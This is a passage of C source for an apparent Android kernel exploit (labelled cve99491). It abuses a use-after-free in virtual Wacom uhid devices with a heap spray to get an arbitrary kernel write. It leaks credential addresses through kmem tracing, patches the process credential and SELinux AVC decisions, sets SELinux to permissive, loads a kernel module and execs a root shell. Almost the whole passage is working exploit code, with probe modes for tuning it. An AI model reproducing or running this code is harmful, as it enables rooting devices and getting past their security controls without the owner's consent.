    unsigned a = 0, b = 0, c = 0, d = 0;

    if (f < 0)
        return 0xffffffffu;
    {
        int n = (int)read(f, sb, sizeof(sb) - 1);

        close(f);
        if (n <= 0)
            return 0xffffffffu;
        sb[n] = 0;
    }
    {
        char *p = strstr(sb, "\nUid:");

        if (!p)
            return 0xffffffffu;
        if (sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u", &a, &b, &c, &d) < 4)
            return 0xffffffffu;
    }
    return d;
}

static int selinux_enforce_now(void) {
    char b[8];
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/*
 * The reclaimed 2k input_dev carries its own vals pointer in the spray
 * payload, so the pad MUTE report's input_handle_event() performs
 *   dev->vals[dev->num_vals++] = {EV_SW, SW_MUTE_DEVICE, 0}
 * with a fully controlled vals pointer: a fixed 8-byte write at an
 * arbitrary kernel address, with no indirect call (so classic CFI never
 * runs).  The pad descriptor maps the touch switch to TOUCHONOFF, so the
 * stored value is 0 and the word is 05 00 0e 00 00 00 00 00.
 *
 * With syn_zero the sw[] state bit is left clear: the switch event is
 * dropped and input_sync()'s EV_SYN/SYN_REPORT appends input_value(0,0,0)
 * instead -- eight clean zero bytes at the same target.
 */
static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + DEV_SW, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    if (!spray_buf)
        return -1;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    uhid_destroy(fd_t);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_spread(spray_n, spread_ms, spray_buf);
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(150000);
    rc = 0;
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

/* Eight clean zero bytes at `target`: the switch event is dropped (its
 * state bit is left clear) and input_sync stores EV_SYN{0,0,0} at
 * vals[0].  Used to zero cred->fsuid/fsgid (+0x1c) so root-owned files
 * pass the DAC owner check without CAP_DAC_OVERRIDE. */
static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

/* --- wait-mode child -------------------------------------------------- */

#define CHILD_HELLO 0x9941cce1U

/* Result of the bounded post-euid root probe; sent over the child pipe. */
struct root_probe_result {
    int32_t  rc;          /* setresuid(0,0,0) return value */
    uint32_t err;         /* errno from setresuid */
    uint32_t uid, euid, suid, fsuid;
    uint32_t gid, egid, sgid, fsgid;
    uint32_t enforce;     /* SELinux mode at probe time */
    uint32_t reserved;
    uint64_t cap_inh, cap_prm, cap_eff, cap_bnd, cap_amb;
};

struct cap_read_probe_result {
    int32_t open_ok;
    int32_t open_err;
    int32_t read_ok;
    int32_t read_err;
};

struct avc_probe_result {
    uint64_t node;
    int64_t  write_ret;
    int32_t  open_ok, open_err, write_err;
    int32_t  enforce_before, enforce_after, fsuid;
    int32_t  restore_attempted, restore_ret, restore_err;
    int32_t  hits_first, hits_second;
    int32_t  write2_ret, write2_err;
    uint64_t node_second;
    uint64_t candidates[8];
};

struct avc_grant_result {
    int32_t  open_ok, open_err;
    int64_t  write0_ret;
    int32_t  write0_err;
    int32_t  enforce_mid;
    int32_t  restore_attempted;
    int64_t  restore_ret;
    int32_t  restore_err;
    int32_t  enforce_final;
};

/*
 * The parent leaves /data/local/tmp/ksu.cfg with "inline <slide> <syms>"
 * before releasing the child.  Everything after the credential patch
 * talks through files, so the log is redirected to cve99491.ksu.out.
 * The permissive window was opened by the parent's AVC grant; the loader
 * only has to cover finit_module and then restore Enforcing.
 */
static void ksu_child_stage(void) {
    char cb[256], mode[16] = "", syms[160] = "";
    unsigned long long slide = 0;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY);
    int n, rc;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %159s", mode, &slide, syms) < 2)
        return;
    if (!syms[0])
        snprintf(syms, sizeof syms, "%s",
                 "/data/local/tmp/ko-syms-5.15.178.txt");
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("KSU mode=%s slide=%#llx\n", mode, slide);
    (void)fsync(1);
    rc = ksu_boot_inline(slide, syms);
    printf("KSU_DONE rc=%d\n", rc);
}

/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, then hand the shell init-owned fds and exec it.
 * Returns only if execl() fails; the caller exits. */
static void child_final_stage(void) {
    {
        int of = open("/data/local/tmp/cve99491.ksu.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("CHILD_FINAL pid=%d uid=%u\n", (int)getpid(),
           (unsigned)getuid());
    ksu_child_stage();
    /* Diagnostic: fork + exec one system binary with init-owned fds;
     * record the wait status in the proof file. */
    int exec_status = -2;
    {
        pid_t p = fork();
        if (p == 0) {
            int of = open("/data/local/tmp/cve99491.exec.out",
                          O_CREAT | O_WRONLY | O_TRUNC, 0644);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            int nf = open("/dev/null", O_RDONLY);
            if (nf >= 0) {
                dup2(nf, 0);
                if (nf > 2)
                    close(nf);
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execl("/system/bin/getenforce", "getenforce", (char *)NULL);
            _exit(111);
        }
        if (p > 0) {
            int ws = 0;
            waitpid(p, &ws, 0);
            exec_status = ws;
        }
    }
    /* In-process proof: this task now runs with the patched credential. */
    {
        int pf = open("/data/local/tmp/cve99491.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (pf >= 0) {
            char ctx[128] = "?";
            int cf = open("/proc/self/attr/current", O_RDONLY);
            if (cf >= 0) {
                int n = (int)read(cf, ctx, sizeof(ctx) - 1);
                close(cf);
                if (n > 0) {
                    while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                        n--;
                    ctx[n] = 0;
                }
            }
            char caps[512] = "";
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    static const char *keys[] = {
                        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:"
                    };
                    size_t cl = 0;
                    for (int k = 0; k < 4; k++) {
                        char *p = strstr(sb, keys[k]);
                        if (!p)
                            continue;
                        char *e = strchr(p, '\n');
                        int len = e ? (int)(e - p) : (int)strlen(p);
                        if (cl + (size_t)len + 2 < sizeof(caps)) {
                            memcpy(caps + cl, p, (size_t)len);
                            cl += (size_t)len;
                            caps[cl++] = '\n';
                            caps[cl] = 0;
                        }
                    }
                }
            }
            char out[768];
            int on = snprintf(out, sizeof out,
                              "CHILD uid=%u euid=%u gid=%u pid=%d\n"
                              "ctx=%s\n%s"
                              "exec_status=%#x (0=ran, status<<8 =failed, "
                              "low7=signal)\n",
                              (unsigned)getuid(), (unsigned)geteuid(),
                              (unsigned)getgid(), (int)getpid(), ctx, caps,
                              (unsigned)exec_status);
            (void)!write(pf, out, (size_t)on);
            close(pf);
        }
    }
    /* Hand the shell fds opened by this (ksu) domain: inherited
     * shell-labelled fds would be denied by the fd-use check after the
     * domain move. */
    {
        int of = open("/data/local/tmp/cve99491.sh.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
        int nf = open("/dev/null", O_RDONLY);
        if (nf >= 0) {
            dup2(nf, 0);
            if (nf > 2)
                close(nf);
        }
        for (int i = 3; i < 64; i++)
            close(i);
    }
    execl("/system/bin/sh", "sh", "-c",
          "id; echo ---; getenforce; echo ---; "
          "cat /proc/self/attr/current; echo ---; "
          "grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' "
          "/proc/self/status",
          (char *)NULL);
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        ssize_t n = read(3, &c, 1);
        uint32_t ids[2];
        if (n <= 0) {
            usleep(10000);
            continue;
        }
        ids[0] = (uint32_t)getuid();
        ids[1] = (uint32_t)getgid();
        if (c == 'X') {
            /* Wait for the flag file the parent creates after the cred
             * patch.  init may open shell_data_file, so the polling keeps
             * working across the SID move. */
            for (int i = 0; i < 1200; i++) {
                int gf = open("/data/local/tmp/go.flag", O_RDONLY);
                if (gf >= 0) {
                    char gb;
                    (void)!read(gf, &gb, 1);
                    close(gf);
                    break;
                }
                usleep(100000);
            }
            child_final_stage();
            _exit(3);
        } else if (c == 'E') {
            /* Userspace side channel for the direct vals path: the
             * caller writes cred+0x10, so euid reports the hit. */
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'C') {
            uint64_t caps[2] = { 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                }
            }
            (void)!write(4, caps, sizeof(caps));
        } else if (c == 'U') {
            /* Bounded root probe: only changes this temporary child's own
             * real/effective/saved UID, then reports exact credentials and
             * capability sets. No kernel write, no file write, no persistent
             * state change. */
            struct root_probe_result pr;
            uid_t ru = 0, eu = 0, su = 0;
            gid_t rg = 0, eg = 0, sg = 0;
            memset(&pr, 0, sizeof(pr));
            errno = 0;
            pr.rc = setresuid(0, 0, 0);
            pr.err = (uint32_t)errno;
            getresuid(&ru, &eu, &su);
            getresgid(&rg, &eg, &sg);
            pr.uid = (uint32_t)ru;
            pr.euid = (uint32_t)eu;
            pr.suid = (uint32_t)su;
            pr.fsuid = (uint32_t)child_fsuid();
            pr.gid = (uint32_t)rg;
            pr.egid = (uint32_t)eg;
            pr.sgid = (uint32_t)sg;
            {
                int gf = open("/proc/self/status", O_RDONLY);
                if (gf >= 0) {
                    char sb[4096];
                    int sl = (int)read(gf, sb, sizeof(sb) - 1);
                    close(gf);
                    if (sl > 0) {
                        char gline[128] = "";
                        sb[sl] = 0;
                        char *g = strstr(sb, "\nGid:");
                        if (g) {
                            char *e = strchr(g + 1, '\n');
                            int ln = e ? (int)(e - (g + 1)) : (int)strlen(g + 1);
                            if (ln > 0 && ln < (int)sizeof(gline)) {
                                memcpy(gline, g + 1, (size_t)ln);
                                gline[ln] = 0;
                            }
                        }
                        if (sscanf(gline, "Gid:\t%u\t%u\t%u\t%u",
                                   &pr.gid, &pr.egid, &pr.sgid, &pr.fsgid) != 4)
                            pr.fsgid = 0xffffffffu;
                        static const char *cnames[] = {
                            "CapInh:", "CapPrm:", "CapEff:", "CapBnd:", "CapAmb:"
                        };
                        uint64_t *cdst[] = {
                            &pr.cap_inh, &pr.cap_prm, &pr.cap_eff, &pr.cap_bnd, &pr.cap_amb
                        };
                        for (int k = 0; k < 5; k++) {
                            char *p = strstr(sb, cnames[k]);
                            if (p)
                                *cdst[k] = strtoull(p + strlen(cnames[k]), NULL, 16);
                        }
                    }
                }
            }
            pr.enforce = (uint32_t)selinux_enforce_now();
            (void)!write(4, &pr, sizeof(pr));
        } else if (c == 'T') {
            /* Harmless CAP_DAC_OVERRIDE/READ_SEARCH practical test. Report
             * only open/read status and errno; never send file contents. */
            struct cap_read_probe_result rr;
            memset(&rr, 0, sizeof(rr));
            errno = 0;
            int tf = open("/data/system/packages.xml", O_RDONLY | O_CLOEXEC);
            if (tf < 0) {
                rr.open_err = errno;
            } else {
                char one;
                rr.open_ok = 1;
                errno = 0;
                ssize_t rn = read(tf, &one, 1);
                rr.read_ok = rn == 1;
                rr.read_err = rr.read_ok ? 0 : (rn < 0 ? errno : -1);
                one = 0;
                close(tf);
            }
            (void)!write(4, &rr, sizeof(rr));
        } else if (c == 'A') {
            /* Non-patching AVC observation: the only deny-trigger is writing
             * "0" while currently enforcing. If that unexpectedly succeeds,
             * immediately write "1" back (the process that just passed the
             * check can also restore it). No avc_node bytes are modified.
             *
             * Improved identification: open the file BEFORE arming the trace,
             * so only allocations made inside the write(2) call are collected.
             * Enumerate every avc_alloc_node return for this pid. If denied,
             * repeat the denied write under a fresh trace: a cached decision
             * should return without allocating another node. */
            struct avc_probe_result ar;
            unsigned char *tb = malloc(TRACE_BUF_BYTES);
            memset(&ar, 0, sizeof(ar));
            ar.enforce_before = selinux_enforce_now();
            ar.fsuid = (int32_t)child_fsuid();
            int acpu = sched_getcpu();
            if (acpu < 0)
                acpu = 0;
            int af = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
            if (af < 0) {
                ar.open_err = errno;
            } else {
                ar.open_ok = 1;
                trace_reset();
                trace_wr(TR_PATH "/tracing_on", "1");
                errno = 0;
                ssize_t aw = write(af, "0", 1);
                ar.write_ret = (int64_t)aw;
                if (aw < 0)
                    ar.write_err = errno;
                trace_wr(TR_PATH "/tracing_on", "0");
                if (tb) {
                    long tn = trace_read_cpu(acpu, tb, TRACE_BUF_BYTES);
                    if (tn > 0) {
                        ar.node = trace_avc_ptr(tb, (size_t)tn, (int)getpid());
                        ar.hits_first = g_avc_hit_count;
                        for (int q = 0; q < g_avc_hit_count && q < 8; q++)
                            ar.candidates[q] = g_avc_hit_ptrs[q];
                    }
                }
                if (aw == 1) {
                    ar.restore_attempted = 1;
                    int rf = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                    if (rf < 0) {
                        ar.restore_err = errno;
                        ar.restore_ret = -1;
                    } else {
                        errno = 0;
                        ssize_t rw = write(rf, "1", 1);
                        ar.restore_ret = (int32_t)rw;
                        if (rw < 0)
                            ar.restore_err = errno;
                        close(rf);
                    }
                } else {
                    /* Second denied attempt, traced separately, to see if the
                     * decision is cached (expect zero new avc_node allocs). */
                    lseek(af, 0, SEEK_SET);
                    trace_reset();
                    trace_wr(TR_PATH "/tracing_on", "1");
                    errno = 0;
                    ssize_t aw2 = write(af, "0", 1);
                    ar.write2_ret = (int32_t)aw2;
                    if (aw2 < 0)
                        ar.write2_err = errno;
                    trace_wr(TR_PATH "/tracing_on", "0");
                    if (tb) {
                        long tn2 = trace_read_cpu(acpu, tb, TRACE_BUF_BYTES);
                        if (tn2 > 0) {
                            ar.node_second = trace_avc_ptr(tb, (size_t)tn2, (int)getpid());
                            ar.hits_second = g_avc_hit_count;
                        }
                    }
                    if (aw2 == 1) {
                        ar.restore_attempted = 1;
                        int rf = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                        if (rf < 0) {
                            ar.restore_err = errno;
                            ar.restore_ret = -1;
                        } else {
                            errno = 0;
                            ssize_t rw = write(rf, "1", 1);
                            ar.restore_ret = (int32_t)rw;
                            if (rw < 0)
                                ar.restore_err = errno;
                            close(rf);
                        }
                    }
                }
                close(af);
            }
            free(tb);
            ar.enforce_after = selinux_enforce_now();
            printf("[child] avc-probe open=%d open_err=%d write_ret=%lld write_err=%d fsuid=%d node=%#llx enforce_before=%d restore=%d/%d errno=%d enforce_after=%d\n",
                   ar.open_ok, ar.open_err, (long long)ar.write_ret, ar.write_err,
                   ar.fsuid, (unsigned long long)ar.node, ar.enforce_before,
                   ar.restore_attempted, ar.restore_ret, ar.restore_err,
                   ar.enforce_after);
            printf("[child] avc-probe write-only trace first_hits=%d second_hits=%d write2_ret=%d write2_err=%d second_node=%#llx\n",
                   ar.hits_first, ar.hits_second, ar.write2_ret, ar.write2_err,
                   (unsigned long long)ar.node_second);
            for (int q = 0; q < ar.hits_first && q < 8; q++)
                printf("[child] avc-candidate-first[%d]=%#llx\n", q,
                       (unsigned long long)ar.candidates[q]);
            (void)!write(4, &ar, sizeof(ar));
        } else if (c == 'G') {
            /* After the parent's single AVC flags write: try setenforce 0,
             * read the result, then immediately restore Enforcing with a
             * fresh fd. Only available in the bounded --avc-grant mode. */
            struct avc_grant_result gr;
            memset(&gr, 0, sizeof(gr));
            int gf = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
            if (gf < 0) {
                gr.open_err = errno;
            } else {
                gr.open_ok = 1;
                errno = 0;
                ssize_t w0 = write(gf, "0", 1);
                gr.write0_ret = (int64_t)w0;
                if (w0 < 0)
                    gr.write0_err = errno;
                close(gf);
            }
            gr.enforce_mid = selinux_enforce_now();
            if (gr.write0_ret == 1) {
                gr.restore_attempted = 1;
                int rf = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                if (rf < 0) {
                    gr.restore_err = errno;
                    gr.restore_ret = -1;
                } else {
                    errno = 0;
                    ssize_t w1 = write(rf, "1", 1);
                    gr.restore_ret = (int64_t)w1;
                    if (w1 < 0)
                        gr.restore_err = errno;
                    close(rf);
                }
            }
            gr.enforce_final = selinux_enforce_now();
            printf("[child] avc-grant open=%d errno=%d write0_ret=%lld errno=%d enforce_mid=%d restore_attempted=%d restore_ret=%lld errno=%d enforce_final=%d\n",
                   gr.open_ok, gr.open_err, (long long)gr.write0_ret, gr.write0_err,
                   gr.enforce_mid, gr.restore_attempted, (long long)gr.restore_ret,
                   gr.restore_err, gr.enforce_final);
            (void)!write(4, &gr, sizeof(gr));
        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the new avc_node address.  The enforce file is
             * opened through its owner DAC bits (fsuid 0); the write is
             * denied until the parent patches the node's flags. */
            unsigned long long node = 0;
            unsigned char *tb = malloc(TRACE_BUF_BYTES);
            int cpu = sched_getcpu();
            int open_ok = 0, oerr = 0;
            unsigned fsu = child_fsuid();

            if (cpu < 0)
                cpu = 0;
            trace_reset();
            trace_wr(TR_PATH "/tracing_on", "1");
            {
                int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (ef >= 0) {
                    open_ok = 1;
                    (void)!write(ef, "0", 1);
                    close(ef);
                } else {
                    oerr = errno;
                }
            }
            trace_wr(TR_PATH "/tracing_on", "0");
            if (tb) {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                /* Without a successful open the write never reaches
                 * sel_write_enforce, so any avc allocation in the
                 * window belongs to another check and must not be
                 * patched. */
                if (open_ok && tn > 0)
                    node = trace_avc_ptr(tb, (size_t)tn, (int)getpid());
                free(tb);
            }
            printf("[child] avc trigger open=%d errno=%d fsuid=%u "
                   "node=%#llx\n", open_ok, oerr, fsu, node);
            {
                struct {
                    uint64_t node;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                } rb;

                rb.node = node;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                (void)!write(4, &rb, sizeof(rb));
            }
        } else if (c == 'R') {
            uint32_t enf = 0xffffffffu;
            int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
            }
            enf = (uint32_t)selinux_enforce_now();
            printf("[child] avc retry enforce=%u\n", enf);
            (void)!write(4, &enf, sizeof(enf));
        } else if (c == 'Q') {
            _exit(0);
        }
    }
}

static int read_full(int fd, void *buf, size_t n) {
    unsigned char *p = buf;
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */
static pid_t spawn_wait_child(int cpu, int *go_out, int *st_out) {
    int go[2], st[2];
    if (pipe(go) || pipe(st))
        return -1;
    pid_t p = fork();
    if (p == 0) {
        char ch;
        int g2, s2;
        cpu_set_t set;
        close(go[1]);
        close(st[0]);
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        sched_setaffinity(0, sizeof(set), &set);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        execl("/proc/self/exe", "exp", "wait", (char *)NULL);
        _exit(127);
    }
    if (p < 0) {
        close(go[0]);
        close(go[1]);
        close(st[0]);
        close(st[1]);
        return -1;
    }
    close(go[0]);
    close(st[1]);
    *go_out = go[1];
    *st_out = st[0];
    return p;
}

/*
 * Non-UAF validation checkpoint: only exercise the tracefs credential path.
 * Forks a child that re-execs normally, drains the raw ring, and reports
 * whether the expected cred allocation (CRED_REQ + CRED_SITE_LOW21) and LSM
 * blob pair (BLOB_SITE_LOW21) appear. It never creates virtual Wacom devices
 * after the earlier leak and never calls the spray/UAF functions.
 */
static int trace_only_credential_check(int cpu) {
    unsigned char *raw = malloc(TRACE_BUF_BYTES);
    if (!raw) {
        fprintf(stderr, "[-] trace-only malloc failed\n");
        return 1;
    }
    int ok = 0;
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace-only trace_prepare failed\n");
        free(raw);
        return 1;
    }
    printf("[*] trace-only signatures: cred_req=%#llx cred_site=%#lx blob_site=%#lx\n",
           (unsigned long long)CRED_REQ, (unsigned long)CRED_SITE_LOW21,
           (unsigned long)BLOB_SITE_LOW21);
    for (int i = 0; i < 16 && !ok; i++) {
        int g = -1, s = -1;
        pid_t c = spawn_wait_child(cpu, &g, &s);
        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        uint32_t h = 0;
        int hn = read_full(s, &h, sizeof(h));
        int hello_ok = hn == 0 && h == CHILD_HELLO;
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);
        if (n > 0) {
            (void)trace_cred_ptr(raw, (size_t)n, (int)c);
            printf("[*] trace-only try %d hello=%d bytes=%ld pidhits=%d reqhits=%d sitehits=%d cred_matches=%d pairs=%d\n",
                   i + 1, hello_ok, n, g_tr_pidhit, g_tr_reqhit, g_tr_sitehit,
                   g_tr_npts, g_npairs);
            if (hello_ok && g_tr_npts > 0) {
                ok = 1;
                printf("[+] trace-only credential signature verified: first=%#llx candidates=%d\n",
                       g_tr_ptrs[0], g_tr_npts);
                for (int q = 0; q < g_tr_npts && q < 8; q++)
                    printf("[*] trace-only cred candidate[%d]=%#llx\n", q, g_tr_ptrs[q]);
                if (g_npairs > 0) {
                    printf("[+] trace-only blob signature verified: first_blob=%#llx pairs=%d\n",
                           g_pair_blob[0], g_npairs);
                    for (int q = 0; q < g_npairs && q < 8; q++)
                        printf("[*] trace-only pair[%d] cred=%#llx blob=%#llx\n",
                               q, g_pair_cred[q], g_pair_blob[q]);
                }
                else
                    printf("[!] trace-only blob pairing not observed; cred-only fallback remains available\n");
            }
        } else {
            printf("[*] trace-only try %d hello=%d bytes=%ld (no trace data)\n",
                   i + 1, hello_ok, n);
        }
        (void)!write(g, "Q", 1);
        close(g);
        close(s);
        int ws = 0;
        waitpid(c, &ws, 0);
    }
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    trace_reset();
    /* Leave the tiny vendor-default trace ring as it was. */
    trace_wr(TR_PATH "/buffer_size_kb", "7\n");
    free(raw);
    if (!ok) {
        fprintf(stderr, "[-] trace-only credential signature not observed\n");
        return 1;
    }
    printf("[+] trace-only checkpoint passed; no UAF/spray path executed\n");
    return 0;
}

/*
 * Observational UAF-heap diagnostic. It creates/destroys the same synthetic
 * Wacom pair and performs the same skb spray, but NEVER sends the pad report,
 * so the dangling touch_input pointer is not dereferenced. The enlarged kmem
 * trace captures allocations/frees on all CPUs to /data/local/tmp for offline
 * analysis. It does not call input_event/input_report_switch on the freed dev.
 */
static int write_all_bytes(const char *path, const unsigned char *p, size_t n) {
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0)
        return -1;
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w <= 0) { close(fd); return -1; }
        off += (size_t)w;
    }
    close(fd);
    return 0;
}

static int run_kmem_probe(int cpu, long spray_n, long spread_ms) {
    int rc = 1, fd_t = -1, fd_p = -1;
    unsigned char *raw = malloc(TRACE_BUF_BYTES);
    unsigned char *payload = malloc(SPRAY_LEN);
    if (!raw || !payload) { free(raw); free(payload); return 1; }
    if (trace_prepare() != 0) { free(raw); free(payload); return 1; }
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "enable_event:kmem:kfree\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "enable_event:kmem:kmem_cache_free\n");
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_kick();
    usleep(50000);
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    if (spray_setup() < 0)
        goto cleanup;
    build_direct_uaf(payload, SPRAY_LEN, 0, 0);
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto cleanup;
    trace_reset();
    trace_wr(TR_PATH "/tracing_on", "1");
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto stop_trace;
    {
        long t0 = now_ms();
        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    printf("[*] kmem-probe: both start-probed; destroying touch sibling\n");
    uhid_destroy(fd_t);
    usleep(20000);
    printf("[*] kmem-probe: spraying only; NO pad MUTE/TOUCHONOFF report is sent\n");
    spray_spread(spray_n, spread_ms, payload);
    usleep(100000);
    trace_wr(TR_PATH "/tracing_on", "0");
    {
        char path[128], meta[256];
        int mi = -1;
        snprintf(meta, sizeof(meta), "/data/local/tmp/kmem_probe.meta");
        mi = open(meta, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (mi >= 0) {
            dprintf(mi, "pid=%d\ngetpid=%d\ncpu=%d\nspray_n=%ld\nspread_ms=%ld\nSPRAY_LEN=%lu\nTRACE_BUF_BYTES=%lu\n",
                    getpid(), getpid(), cpu, spray_n, spread_ms,
                    (unsigned long)SPRAY_LEN, (unsigned long)TRACE_BUF_BYTES);
            close(mi);
        }
        for (int c = 0; c < 8; c++) {
            long n = trace_read_cpu(c, raw, TRACE_BUF_BYTES);
